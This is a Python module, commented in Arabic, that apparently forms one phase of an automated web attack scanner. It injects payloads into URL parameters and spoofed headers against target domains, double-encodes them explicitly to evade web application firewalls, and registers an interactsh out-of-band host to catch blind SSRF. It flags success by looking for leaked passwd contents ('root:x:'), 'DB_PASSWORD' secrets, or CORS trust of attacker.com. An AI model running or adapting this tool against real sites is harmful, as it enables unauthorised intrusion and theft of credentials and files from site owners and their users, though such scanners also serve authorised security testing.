import requests
import time
import random
import urllib.parse
import os
import subprocess
from config import DELAY, PAYLOAD_MATRIX

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36"
]

def get_interact_url():
    """توليد رابط فريد من نوعه لاصطياد الثغرات العمياء (Blind OOB)"""
    try:
        # استدعاء أداة interactsh-client التي سنثبتها على السيرفر
        result = subprocess.check_output("interactsh-client -n 1 -silent", shell=True).decode().strip()
        return result
    except:
        return None

def run_scanner(domain_name):
    """
    محرك الحقن المتطور: يجمع بين الـ 7 ثغرات، حقن الـ Headers، والـ Blind OOB Testing.
    """
    print(f"\n[🚀] PHASE 4: Full-Spectrum & OOB Injection for {domain_name}...")
    
    domain_dir = os.path.join("data", domain_name)
    filtered_dir = os.path.join(domain_dir, "filtered")
    vulnerable_log = os.path.join(domain_dir, "potential_vulns.txt")

    if not os.path.exists(filtered_dir):
        print("[-] No targets found in filtered directory.")
        return

    # توليد رابط للصيد الأعمى (Blind SSRF)
    oob_link = get_interact_url()
    if oob_link:
        print(f"[*] OOB Server Ready: {oob_link}")
        # إضافة الرابط لمصفوفة الحمولات آلياً لتجربته في كل مكان حساس
        PAYLOAD_MATRIX["ssrf"].append(f"http://{oob_link}")

    for category in os.listdir(filtered_dir):
        cat_name = category.replace(".txt", "")
        with open(os.path.join(filtered_dir, category), "r") as f:
            urls = [line.strip() for line in f if line.strip()]

        print(f"[*] Probing {len(urls)} targets for {cat_name.upper()}...")
        payload_list = PAYLOAD_MATRIX.get(cat_name, ["test"])

        for url in urls:
            found_in_url = False
            for payload in payload_list:
                if found_in_url: break

                # تجربة التشفير العادي والمزدوج لتجاوز الـ WAF
                for final_payload in [payload, urllib.parse.quote(urllib.parse.quote(payload))]:
                    
                    # 1. حقن الـ Headers الاستراتيجية (بما في ذلك الرابط الأعمى)
                    custom_headers = {
                        "User-Agent": random.choice(USER_AGENTS),
                        "Referer": final_payload if cat_name in ["xss", "open_redirect", "ssrf"] else url,
                        "X-Forwarded-For": payload if cat_name in ["ssrf", "idor_sqli"] else "127.0.0.1",
                        "X-Forwarded-Host": oob_link if oob_link else domain_name, # حقن OOB هنا
                        "Client-IP": oob_link if cat_name == "ssrf" else "127.0.0.1"
                    }

                    # 2. حقن الـ URL
                    test_url = url
                    if "=" in url:
                        base_part = url.split("=")[0]
                        test_url = f"{base_part}={final_payload}"

                    try:
                        time.sleep(random.uniform(DELAY, DELAY + 0.5))
                        response = requests.get(
                            test_url, 
                            headers=custom_headers, 
                            timeout=10, # زيادة المهلة لانتظار الـ Blind Callbacks
                            allow_redirects=False,
                            verify=False
                        )
                        
                        is_vuln = False
                        # كشف الانعكاس التقليدي (XSS, LFI, Secrets)
                        if payload in response.text or "root:x:" in response.text or "DB_PASSWORD" in response.text:
                            is_vuln = True
                        
                        # كشف الـ SSRF والتوجيه
                        elif cat_name in ["ssrf", "open_redirect"] and response.status_code in [200, 301, 302]:
                            is_vuln = True
                            
                        # كشف ثغرات CORS
                        elif cat_name == "cors" and "attacker.com" in response.headers.get("Access-Control-Allow-Origin", ""):
                            is_vuln = True

                        if is_vuln:
                            print(f"  [🚨] SIGNAL: {cat_name.upper()} detected at {test_url}")
                            with open(vulnerable_log, "a") as v:
                                v.write(f"--- VULNERABILITY SIGNAL ---\nType: {cat_name.upper()}\nURL: {test_url}\nPayload: {payload}\n\n")
                            found_in_url = True 
                            break 

                    except Exception:
                        continue

    print(f"[✔] Scan complete. Check Interactsh for any Blind Callbacks.")
